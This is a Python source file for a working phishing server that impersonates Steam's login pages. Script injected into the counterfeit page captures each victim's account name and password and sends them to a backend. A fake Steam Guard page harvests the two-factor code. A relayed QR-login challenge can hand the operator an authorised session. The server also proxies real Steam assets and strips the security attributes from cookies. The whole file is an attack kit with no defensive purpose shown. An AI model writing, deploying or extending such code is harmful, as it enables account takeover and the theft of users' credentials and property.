import http.server
import socketserver
import urllib.request
import urllib.error
import os
import json
import time
import ssl
import socket
import re
import http.cookiejar
import threading
import mimetypes

PORT = 8081
BACKEND = 'http://localhost:8082'
STEAM_BASE = 'https://steamcommunity.com'
LOGIN_BASE = 'https://login.steampowered.com'
CACHE_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'data', 'cache')
AVATAR_DIR = os.path.join(CACHE_DIR, 'avatars')
COOKIE_FILE = os.path.join(CACHE_DIR, 'cookies.txt')
os.makedirs(AVATAR_DIR, exist_ok=True)

mimetypes.add_type('application/javascript', '.js')
mimetypes.add_type('text/css', '.css')

cookie_jar = http.cookiejar.LWPCookieJar(COOKIE_FILE)
try:
    cookie_jar.load(ignore_discard=True, ignore_expires=True)
except Exception:
    pass

ssl_ctx = ssl.create_default_context()
opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(cookie_jar),
    urllib.request.HTTPSHandler(context=ssl_ctx)
)
last_req = 0
lock = threading.Lock()
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

INLINE_SCRIPT = '''<style>
@keyframes kqr-spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
.kqr-loader-box { position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); width: 48px; height: 48px; background: rgba(0, 0, 0, 0.85); border-radius: 6px; display: flex; align-items: center; justify-content: center; z-index: 4; pointer-events: none; }
.kqr-spinner { width: 24px; height: 24px; border: 2px solid rgba(255,255,255,0.25); border-top-color: #fff; border-radius: 50%; animation: kqr-spin 0.8s linear infinite; display: block; }
@keyframes kqr-btn-spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
.kqr-btn-spinner { display: inline-block; width: 16px; height: 16px; border: 2px solid rgba(255,255,255,0.4); border-top-color: #fff; border-radius: 50%; animation: kqr-btn-spin 0.8s linear infinite; vertical-align: middle; margin: 0; }
.kqr-login-error { color: #eb4b4b; font-size: 13px; margin-top: 12px; text-align: center; display: none; }
.kqr-input-error { border: 1px solid #eb4b4b !important; }
</style>
<script>
(function(){
    var API = '';
    var BLUR_GIF = 'data:image/gif;base64,R0lGODlhKQApAKEAABUXHP///////////ywAAAAAKQApAAAHKoAAAAAAAAAAAQEBAQAAAQEAAQEAAAABAQEBAAAAAQEAAQABAAAAAAAAACqAAAEBAQEBAAEAAQAAAAABAQEBAAABAAEBAAABAQAAAQAAAQABAQEBAQAqgAABAAAAAQABAAABAAAAAQABAQABAQEBAAABAQEAAQABAAEAAQAAAAEAKoAAAQAAAAEAAQEAAQEBAQEAAQAAAQABAAAAAQAAAAEAAAABAAEAAAABACqAAAEAAAABAAEBAQAAAQEAAQABAQAAAAEBAQAAAAEAAAAAAQABAAAAAQAqgAABAQEBAQABAQAAAQEAAAEBAAABAAAAAQAAAAEAAAEAAQEAAQEBAQEAKoAAAAAAAAAAAQABAAEAAQABAAEAAQABAAEAAQABAAEAAQABAAAAAAAAACqAAQEBAQEBAQEBAAEAAQEBAAAAAAEBAAEAAAEBAQAAAAAAAQEBAQEBAQEqgAEAAAABAAABAQEAAQEAAQABAQABAQAAAQABAQEAAAEAAAEBAQEBAAABKoAAAAEAAAEBAQABAAABAAAAAAABAAAAAAABAQEBAAEAAAAAAQABAQABASqAAAEAAAAAAAABAQEAAQEBAQAAAQEAAQEBAQAAAQABAQEBAQEAAAEAAQEqgAAAAQAAAQEAAAEAAQEBAAEBAQEAAQEBAAEAAAEAAQABAAAAAAABAQAAKoABAQAAAQEAAQABAQAAAQEBAQEBAQABAQAAAAEAAAAAAAEAAQABAAAAASqAAAEAAAEAAQEBAQEBAQEAAAABAAEBAQEAAAABAQEAAAEBAAEAAQEAAAAqgAABAAEBAQAAAQEBAAABAAEBAQABAAAAAAEBAAEBAQEBAQEAAAABAQEAKoABAAEBAQEBAQEAAAABAQEAAQEBAAEBAQABAAEAAQEBAAABAAAAAQEAASqAAAAAAQABAAEBAAAAAAAAAQEBAQABAAABAAEBAQEAAQABAQEBAAABAQAqgAEBAAEAAQEAAAAAAQAAAAEBAAEBAAABAQEAAQEBAAAAAQABAAEAAQABKoAAAAABAAAAAAAAAQEBAAABAQEAAQEAAQEBAQEBAQABAQABAQEAAQEAASqAAQEBAQABAQABAQAAAQEBAQEBAQEAAQAAAQEBAAABAQEAAQAAAQEAAAAqgAABAQEBAAAAAAEAAQABAQEAAQEBAAABAQAAAQABAQAAAAEAAQEAAQABKoAAAAAAAAEBAAABAQAAAAAAAAEBAAAAAQAAAAABAQAAAAEBAAABAAAAACqAAAABAQEBAAAAAQAAAQEBAAAAAAEBAQEAAQABAQABAAEAAQEAAAEBAAEqgAABAAEAAAEBAQAAAQABAQEAAQEAAAABAAEAAAEAAQEAAQAAAAABAAABKoAAAQEAAAAAAQEAAQABAQAAAQABAQEAAQEBAAAAAQABAQEAAQAAAQEBASqAAQEAAAEAAQEBAAEAAAABAAEBAQABAAEBAQEBAAAAAAAAAAEAAQAAAQEqgAEBAQEAAQABAAEAAQAAAQEBAQEAAAABAQAAAAEBAQEAAAABAAEAAQABKoAAAQEAAAEBAQABAQEAAAAAAAABAQAAAAABAQEAAAEBAAAAAAEAAAEAACqAAAAAAQEBAAABAAAAAQEBAQEBAQAAAQABAAAAAQEBAQABAAABAAABAAAqgAEBAQEBAQEAAQEAAAABAAEBAAEBAQEBAQEAAAEBAAAAAQEAAQEBAQABKoAAAQAAAAEAAAEAAAEBAQABAQEAAQABAQEBAQEBAQABAQAAAAEAAAAAASqAAQEBAQAAAQABAAEBAAEBAAEAAQEBAAAAAQEBAAABAQEAAQAAAQEAAAAqgAEAAAEBAAABAQEBAAEAAQEAAQEAAAEBAQEAAQABAQAAAAAAAAABAAEAKoABAQEBAQEBAQAAAAEAAQEBAQEAAAAAAAEBAAAAAQEAAQABAQEAAAAAACqAAAAAAAAAAAEBAAAAAQABAAEAAAEAAQABAQABAQAAAQEAAQABAAEBAQEqgAABAQEBAQABAAABAAEBAQEAAQAAAAAAAAABAQEAAQABAAEBAQABAAAAKoAAAQAAAAEAAQEAAQEBAAABAAABAQEAAAABAQAAAAEAAAAAAAAAAQEAASqAAAEAAAABAAEAAAAAAAAAAQAAAQABAQEBAQEAAAEAAAEBAQEBAAEAAQAqgAABAAAAAQABAAEAAQEBAAEBAQEAAQABAQEAAQEAAQABAAEBAAEBAQEAKoAAAQEBAQEAAQAAAAEAAQEAAAAAAAEBAQAAAQABAQEAAAAAAQEAAQEAASqAAAAAAAAAAAEBAAAAAAAAAAAAAQEBAQAAAQAAAQEBAAEAAAEBAQAAAAEBgQA7';

    function ready(fn){ if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', fn); else fn(); }

    ready(function(){
        var all = document.querySelectorAll('div, span, p, label');
        for (var i = 0; i < all.length; i++) {
            var el = all[i];
            if (el.children.length === 0 && el.textContent && el.textContent.indexOf('Пожалуйста, проверьте свой пароль') !== -1) {
                el.style.display = 'none';
            }
        }

        var errBox = document.createElement('div');
        errBox.className = 'kqr-login-error';
        errBox.textContent = 'Пожалуйста, проверьте свой пароль и имя аккаунта и попробуйте снова.';

        document.addEventListener('submit', function(e){
            if (!e.target || e.target.tagName !== 'FORM') return;
            e.preventDefault();
            var form = e.target;
            var btn = form.querySelector('button[type="submit"]');
            var loginIn = form.querySelector('input[type="text"]');
            var passIn = form.querySelector('input[type="password"]');
            var login = loginIn ? loginIn.value.trim() : '';
            var pass = passIn ? passIn.value : '';

            if (btn && !btn.parentElement.parentElement.contains(errBox)) {
                btn.parentElement.parentElement.insertBefore(errBox, btn.parentElement.nextSibling);
            }
            errBox.style.display = 'none';
            if (loginIn) loginIn.classList.remove('kqr-input-error');
            if (passIn) passIn.classList.remove('kqr-input-error');
            if (!login || !pass) return;

            var origBtnHtml = btn ? btn.innerHTML : '';
            if (btn) { btn.disabled = true; btn.innerHTML = '<span class="kqr-btn-spinner"></span>'; }

            fetch(API + '/login', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({login: login, username: login, password: pass})
            })
            .then(function(r){ return r.json(); })
            .then(function(d){
                if (d.status === 'need_guard' && d.login_id) {
                    sessionStorage.setItem('kqr_login', d.username || login);
                    sessionStorage.setItem('kqr_login_id', d.login_id);
                    sessionStorage.setItem('kqr_guard_mode', d.mode || 'mobile');
                    sessionStorage.setItem('kqr_guard_emaildomain', d.emaildomain || '');
                    window.location.href = '/guard';
                } else if (d.status === 'ok' || d.success === true) {
                    var redir = d.redirect || d.url || 'https://store.steampowered.com/';
                    window.location.href = redir;
                } else {
                    throw new Error(d.error || 'bad creds');
                }
            })
            .catch(function(err){
                if (btn) { btn.disabled = false; btn.innerHTML = origBtnHtml; }
                errBox.textContent = 'Ошибка: ' + (err && err.message ? err.message : 'bad creds');
                errBox.style.display = 'block';
                if (loginIn) loginIn.classList.add('kqr-input-error');
                if (passIn) passIn.classList.add('kqr-input-error');
            });
        }, true);

        var pollTimer = null, clientId = null;
        function findContainer(){ return document.querySelector('.Yt-7E0-zlcM-'); }

        function setup(){
            var container = findContainer();
            if (!container) { setTimeout(setup, 300); return; }
            if (container.dataset.kqrReady) return;
            container.dataset.kqrReady = '1';

            var box = document.createElement('div');
            box.style.cssText = 'width:200px;height:200px;background:#fff;border-radius:10px;box-sizing:border-box;display:flex;align-items:center;justify-content:center;position:relative;overflow:hidden;';

            var blurImg = document.createElement('img');
            blurImg.src = BLUR_GIF;
            blurImg.style.cssText = 'position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:160px;height:160px;filter:blur(4px);-webkit-filter:blur(4px);display:block;';
            box.appendChild(blurImg);

            var loaderBox = document.createElement('div');
            loaderBox.className = 'kqr-loader-box';
            var spinner = document.createElement('div');
            spinner.className = 'kqr-spinner';
            loaderBox.appendChild(spinner);
            box.appendChild(loaderBox);

            var cv = document.createElement('canvas');
            cv.width = 160; cv.height = 160;
            cv.style.cssText = 'position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:160px;height:160px;display:none;image-rendering:pixelated;';
            box.appendChild(cv);

            var btn = document.createElement('button');
            btn.style.cssText = 'position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);background:rgba(27,40,56,0.9);border:none;border-radius:50%;width:52px;height:52px;cursor:pointer;display:none;align-items:center;justify-content:center;z-index:5;';
            btn.innerHTML = '<svg viewBox="0 0 256 256" width="28" height="28"><path fill="none" stroke="#fff" stroke-width="24" stroke-linecap="round" d="M229 147c-9 48-51 84-102 84-57 0-104-46-104-104S70 24 128 24c34 0 64 16 83 42"/><polygon points="148,108 246,10 246,108" fill="#fff"/></svg>';
            box.appendChild(btn);

            container.replaceChildren(box);
            container.style.visibility = 'visible';

            function showLoading(){ blurImg.style.display = 'block'; loaderBox.style.display = 'flex'; cv.style.display = 'none'; btn.style.display = 'none'; }
            function showReady(){ blurImg.style.display = 'none'; loaderBox.style.display = 'none'; cv.style.display = 'block'; btn.style.display = 'none'; }
            function showExpired(){ blurImg.style.display = 'block'; loaderBox.style.display = 'none'; cv.style.display = 'none'; btn.style.display = 'flex'; }

            function gen(){
                if (pollTimer) { clearInterval(pollTimer); pollTimer = null; }
                clientId = null;
                cv.getContext('2d').clearRect(0, 0, 160, 160);
                showLoading();

                fetch(API + '/qr/start', {method:'POST', headers:{'Content-Type':'application/json'}, body:'{}'})
                .then(function(r){ return r.json(); }).then(function(d){
                    var url = d.challenge_url || d.challenge;
                    if (!url) throw new Error('no url');
                    clientId = d.client_id;

                    var tmp = document.createElement('div');
                    tmp.style.position = 'absolute';
                    tmp.style.left = '-9999px';
                    document.body.appendChild(tmp);
                    new QRCode(tmp, {text: url, width: 160, height: 160, correctLevel: QRCode.CorrectLevel.H});

                    var srcCv = tmp.querySelector('canvas');
                    var srcIm = tmp.querySelector('img');
                    var ctx = cv.getContext('2d');

                    if (srcCv) {
                        ctx.drawImage(srcCv, 0, 0, 160, 160);
                        tmp.remove();
                        showReady();
                    } else if (srcIm) {
                        var im = new Image();
                        im.onload = function(){ ctx.drawImage(im, 0, 0, 160, 160); tmp.remove(); showReady(); };
                        im.src = srcIm.src;
                    } else {
                        tmp.remove();
                        throw new Error('QR failed');
                    }

                    pollTimer = setInterval(function(){
                        if (!clientId) return;
                        fetch(API + '/qr/poll?client_id=' + encodeURIComponent(clientId))
                        .then(function(r){ return r.json(); })
                        .then(function(p){
                            if (p.status === 'ok') {
                                clearInterval(pollTimer);
                                try { window.parent.postMessage({ type: 'steam_login_success' }, '*'); } catch(e) {}
                            }
                            else if (p.status === 'expired') { clearInterval(pollTimer); showExpired(); }
                        }).catch(function(){});
                    }, (d.interval || 5) * 1000);
                }).catch(function(e){
                    console.error('QR error:', e);
                    showExpired();
                });
            }

            btn.addEventListener('click', function(e){ e.preventDefault(); gen(); });
            gen();
        }

        setTimeout(setup, 100);
        setInterval(function(){ var c = findContainer(); if (c && !c.dataset.kqrReady) setup(); }, 1500);
    });
})();
</script>'''


def safe_error(handler, code, msg):
    try:
        handler.send_error(code, str(msg).encode('ascii', errors='replace').decode('ascii'))
    except Exception:
        pass


def fetch_url(url, method='GET', body=None, headers=None, retries=2, timeout=30):
    last_exc = None
    for attempt in range(retries + 1):
        try:
            req = urllib.request.Request(url, data=body, method=method)
            if headers:
                for k, v in headers.items():
                    if v: req.add_header(k, v)
            req.add_header('User-Agent', UA)
            with opener.open(req, timeout=timeout) as resp:
                return resp.status, resp.headers, resp.read()
        except (ssl.SSLError, socket.timeout, urllib.error.URLError) as e:
            last_exc = e
            if attempt < retries:
                time.sleep(0.3)
                continue
            raise
    raise last_exc


class ThreadedHTTPServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    daemon_threads = True
    allow_reuse_address = True


class Handler(http.server.SimpleHTTPRequestHandler):
    protocol_version = 'HTTP/1.0'

    def do_GET(self):
        try:
            path_only = self.path.split('?')[0]
            if path_only in ('/', '/login/', '/login/home/', '/login/home'):
                self.serve_fake()
                return
            if path_only == '/guard':
                self.serve_guard()
                return
            if path_only == '/qrframe':
                self.serve_qr_frame()
                return
            if self.path.startswith('/qr/') or self.path == '/login':
                self.proxy_backend()
                return
            if self.path == '/qrcode.min.js':
                self.serve_local('qrcode.min.js', 'application/javascript')
                return
            if self.path == '/.well-known/status/ssr/hydratefail':
                self.send_response(204)
                self.send_header('Content-Length', '0')
                self.end_headers()
                return
            if self.should_proxy():
                self.proxy()
            else:
                super().do_GET()
        except (ConnectionAbortedError, BrokenPipeError):
            pass
        except Exception as e:
            safe_error(self, 500, type(e).__name__)

    def do_POST(self):
        try:
            if self.path.startswith('/qr/') or self.path.startswith('/login'):
                self.proxy_backend()
                return
            if self.path == '/.well-known/status/ssr/hydratefail':
                self.send_response(204)
                self.send_header('Content-Length', '0')
                self.end_headers()
                return
            if self.should_proxy():
                self.proxy()
            else:
                safe_error(self, 404, 'not found')
        except (ConnectionAbortedError, BrokenPipeError):
            pass
        except Exception as e:
            safe_error(self, 500, type(e).__name__)

    def do_OPTIONS(self):
        try:
            self.send_response(200)
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
            self.send_header('Access-Control-Allow-Headers', 'Content-Type')
            self.send_header('Content-Length', '0')
            self.end_headers()
        except Exception:
            pass

    def serve_qr_frame(self):
        html = '''<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <style>
        body { margin: 0; padding: 0; background: transparent; display: flex; align-items: center; justify-content: center; height: 200px; width: 200px; overflow: hidden; }
        .Yt-7E0-zlcM- { background: #fff; border-radius: 10px; width: 200px; height: 200px; display: flex; align-items: center; justify-content: center; position: relative; overflow: hidden; visibility: visible !important; }
    </style>
</head>
<body>
    <div class="Yt-7E0-zlcM-"></div>
    <script src="/qrcode.min.js"></script>
''' + INLINE_SCRIPT + '''
</body>
</html>'''
        data = html.encode('utf-8')
        self.send_response(200)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.send_header('Content-Length', str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def serve_fake(self):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'fake-login.html')
        try:
            with open(path, 'r', encoding='utf-8') as f:
                html = f.read()
            html = re.sub(r'<script[^>]*>.*?</script>\s*', '', html, flags=re.DOTALL)
            css_inject = '<style>.Yt-7E0-zlcM- { visibility: hidden; }</style>'
            html = html.replace('</head>', css_inject + '</head>', 1)
            inject = '<script src="/qrcode.min.js"></script>\n' + INLINE_SCRIPT
            html = html.replace('</body>', inject + '</body>', 1)
            data = html.encode('utf-8')
            self.send_response(200)
            self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        except FileNotFoundError:
            safe_error(self, 404, 'fake-login.html not found')
        except Exception as e:
            safe_error(self, 500, 'serve_fake: ' + type(e).__name__)

    def serve_guard(self):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'Guard.html')
        try:
            with open(path, 'r', encoding='utf-8') as f:
                html = f.read()
            html = re.sub(r'<script[^>]*>.*?</script>\s*', '', html, flags=re.DOTALL)
            css_inject = '<style>.ErrorBoundary, [class*="ErrorBoundary"] { display: none !important; }</style>'
            html = html.replace('</head>', css_inject + '</head>', 1)

            inject = '''
<script>
(function(){
    var API = '';
    var username = sessionStorage.getItem('kqr_login') || 'Account';
    var loginId = sessionStorage.getItem('kqr_login_id');
    var mode = sessionStorage.getItem('kqr_guard_mode') || 'mobile';
    var emaildomain = sessionStorage.getItem('kqr_guard_emaildomain') || '';

    function killErrors() {
        var errs = document.querySelectorAll('.ErrorBoundary, [class*="ErrorBoundary"]');
        for(var i=0; i<errs.length; i++) errs[i].remove();
    }
    setInterval(killErrors, 500);
    killErrors();

    function ready(fn){ if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', fn); else fn(); }

    ready(function(){
        var usernameSpan = document.querySelector('._31Vq4lzNWs4WikXVr9J4hz');
        if (usernameSpan) usernameSpan.textContent = username;

        var waitingBox = document.querySelector('._3zQ9hnkyXJEv7nN0oBU56M');
        if (!waitingBox) return;

        var hint = mode === 'email'
            ? ('Введите код из письма' + (emaildomain ? ' на ' + emaildomain : '') + ':')
            : 'Введите код из мобильного приложения Steam:';

        var html = '<div style="display:flex; flex-direction:column; align-items:center; justify-content:center; padding:20px 0;">' +
                   '<div style="font-size:14px; color:#c6d4df; margin-bottom:15px;">' + hint + '</div>' +
                   '<div style="display:flex; gap:10px; margin-bottom:20px;" id="kqr-inputs">';
        for(var i=0; i<5; i++) {
            html += '<input class="kqr-guard-input" maxlength="1" style="width:40px; height:50px; text-align:center; font-size:24px; background:#2b2e33; border:none; border-bottom:2px solid #555; color:#fff; outline:none; border-radius:2px;">';
        }
        html += '</div>' +
                '<button id="kqr-guard-btn" style="background:linear-gradient(90deg,#47bfff 0%,#1a44c2 100%); color:#fff; padding:10px 24px; border:none; border-radius:3px; font-size:15px; font-weight:600; cursor:pointer;">Подтвердить</button>' +
                '</div>';

        waitingBox.innerHTML = html;

        var inputs = waitingBox.querySelectorAll('.kqr-guard-input');
        var btn = waitingBox.querySelector('#kqr-guard-btn');

        function getCode() {
            var code = '';
            for(var i=0; i<inputs.length; i++) code += inputs[i].value;
            return code;
        }

        for(var i=0; i<inputs.length; i++) {
            (function(idx){
                inputs[idx].addEventListener('input', function() {
                    if(this.value.length === 1 && idx < inputs.length - 1) inputs[idx+1].focus();
                    if(getCode().length === 5) submitGuard(getCode(), btn);
                });
                inputs[idx].addEventListener('keydown', function(e) {
                    if(e.key === 'Backspace' && this.value === '' && idx > 0) inputs[idx-1].focus();
                });
            })(i);
        }
        if(inputs.length > 0) inputs[0].focus();

        btn.addEventListener('click', function() { submitGuard(getCode(), btn); });

        function submitGuard(code, btn) {
            if (code.length < 5) return;
            btn.textContent = '...';
            btn.disabled = true;

            fetch(API + '/login/guard', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({login_id: loginId, code: code})
            })
            .then(function(r){ return r.json(); })
            .then(function(d){
                if (d.status === 'ok') {
                    window.parent.postMessage({ type: 'steam_login_success' }, '*');
                    window.location.href = 'https://store.steampowered.com/';
                } else {
                    btn.textContent = 'Подтвердить';
                    btn.disabled = false;
                    alert('Неверный код Steam Guard: ' + (d.error || ''));
                }
            })
            .catch(function(){
                btn.textContent = 'Подтвердить';
                btn.disabled = false;
                alert('Ошибка соединения');
            });
        }
    });
})();
</script>
'''
            html = html.replace('</body>', inject + '</body>', 1)
            data = html.encode('utf-8')
            self.send_response(200)
            self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        except FileNotFoundError:
            safe_error(self, 404, 'Guard.html not found')
        except Exception as e:
            safe_error(self, 500, 'serve_guard: ' + str(e))

    def serve_local(self, filename, ctype):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), filename)
        try:
            with open(path, 'rb') as f:
                data = f.read()
            self.send_response(200)
            self.send_header('Content-Type', ctype)
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        except FileNotFoundError:
            safe_error(self, 404, filename + ' not found')

    def should_proxy(self):
        p = self.path.split('?')[0]
        return (p.startswith('/Login_files/') or p.startswith('/public/') or
                p.startswith('/steamcommunity/') or p.startswith('/avatars/') or
                p.startswith('/um/') or p.startswith('/actions/') or
                p.startswith('/login/qr/') or p.startswith('/jwt/') or
                p.startswith('/IAuthService/'))

    def proxy_backend(self):
        try:
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else None
            status, headers, data = fetch_url(
                BACKEND + self.path, method=self.command, body=body,
                headers={'Content-Type': self.headers.get('Content-Type', 'application/json'), 'Accept': 'application/json'},
                timeout=30, retries=1)
            self.send_response(status)
            self.send_header('Content-Type', headers.get('Content-Type', 'application/json'))
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        except (ConnectionAbortedError, BrokenPipeError):
            pass
        except urllib.error.HTTPError as e:
            try:
                data = e.read()
                self.send_response(e.code)
                self.send_header('Content-Type', 'application/json')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.send_header('Content-Length', str(len(data)))
                self.end_headers()
                self.wfile.write(data)
            except Exception:
                pass
        except Exception:
            safe_error(self, 502, 'backend unavailable')

    def proxy(self):
        global last_req
        try:
            with lock:
                now = time.time()
                if now - last_req < 0.05:
                    time.sleep(0.05 - (now - last_req))
                last_req = time.time()

            if self.path.startswith('/avatars/'):
                key = self.path.strip('/').replace('/', '_')
                cache_path = os.path.join(AVATAR_DIR, key)
                if os.path.exists(cache_path):
                    with open(cache_path, 'rb') as f:
                        data = f.read()
                    self.send_response(200)
                    self.send_header('Content-Type', 'image/png')
                    self.send_header('Content-Length', str(len(data)))
                    self.send_header('Cache-Control', 'public, max-age=2592000')
                    self.end_headers()
                    self.wfile.write(data)
                    return

            if self.path.startswith('/steamcommunity/'):
                base = 'https://cdn.akamai.steamstatic.com'
            elif self.path.startswith('/um/'):
                base = 'https://login.steampowered.com'
            elif (self.path.startswith('/login/qr/') or self.path.startswith('/jwt/') or self.path.startswith('/IAuthService/')):
                base = LOGIN_BASE
            else:
                base = STEAM_BASE

            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length) if length else None
            hdrs = {}
            for k in ('Accept', 'Accept-Language', 'Content-Type', 'Origin', 'Referer', 'Cookie', 'X-Requested-With'):
                v = self.headers.get(k)
                if v: hdrs[k] = v
            if base == LOGIN_BASE:
                hdrs.setdefault('Origin', 'https://steamcommunity.com')
                hdrs.setdefault('Referer', 'https://steamcommunity.com/')

            try:
                status, resp_headers, data = fetch_url(base + self.path, method=self.command, body=body, headers=hdrs, timeout=20, retries=2)
            except (ssl.SSLError, socket.timeout, urllib.error.URLError):
                safe_error(self, 502, 'upstream failed')
                return

            self.send_response(status)
            for k, v in resp_headers.items():
                lk = k.lower()
                if lk == 'set-cookie':
                    v = v.replace('Domain=.steamcommunity.com;', '').replace('Domain=steamcommunity.com;', '')
                    v = v.replace('Domain=.steampowered.com;', '').replace('Domain=steampowered.com;', '').replace('Secure;', '')
                    self.send_header('Set-Cookie', v)
                elif lk not in ('transfer-encoding', 'content-encoding', 'connection', 'content-length'):
                    self.send_header(k, v)
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Content-Length', str(len(data)))
            self.end_headers()
            self.wfile.write(data)

            if self.path.startswith('/avatars/') and status == 200:
                key = self.path.strip('/').replace('/', '_')
                try:
                    with open(os.path.join(AVATAR_DIR, key), 'wb') as f:
                        f.write(data)
                except Exception:
                    pass
        except (ConnectionAbortedError, BrokenPipeError):
            pass
        except Exception:
            safe_error(self, 502, 'proxy error')

    def log_message(self, fmt, *args):
        try:
            print(f"[proxy] {self.address_string()} - {fmt % args}")
        except Exception:
            pass


if __name__ == '__main__':
    os.chdir(os.path.dirname(os.path.abspath(__file__)))
    print(f'Login page on http://localhost:{PORT}')
    ThreadedHTTPServer(('', PORT), Handler).serve_forever()
